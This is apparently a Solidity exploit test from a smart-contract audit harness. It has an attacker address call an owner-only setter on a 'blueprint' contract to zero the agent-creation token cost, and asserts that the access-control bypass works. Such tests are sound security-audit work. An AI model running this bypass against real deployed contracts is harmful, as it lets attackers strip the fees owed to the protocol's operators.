// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L10_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _adminSetup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));

        _adminSetup();

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        // Attacker tries to zero out the agent creation cost (should be owner-only).
        bytes memory data = abi.encodeWithSelector(
            blueprint.setCreateAgentTokenCost.selector,
            address(mockToken),
            uint256(0)
        );
        bool ok = _bypass("attackerZeroesCreateAgentCost", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not zero out creation cost");

        // If the bypass had succeeded, cost would now be zero.
        assertEq(blueprint.paymentOpCostMp(address(mockToken), blueprint.CREATE_AGENT_OP()), 0, "cost not zeroed");
    }
}
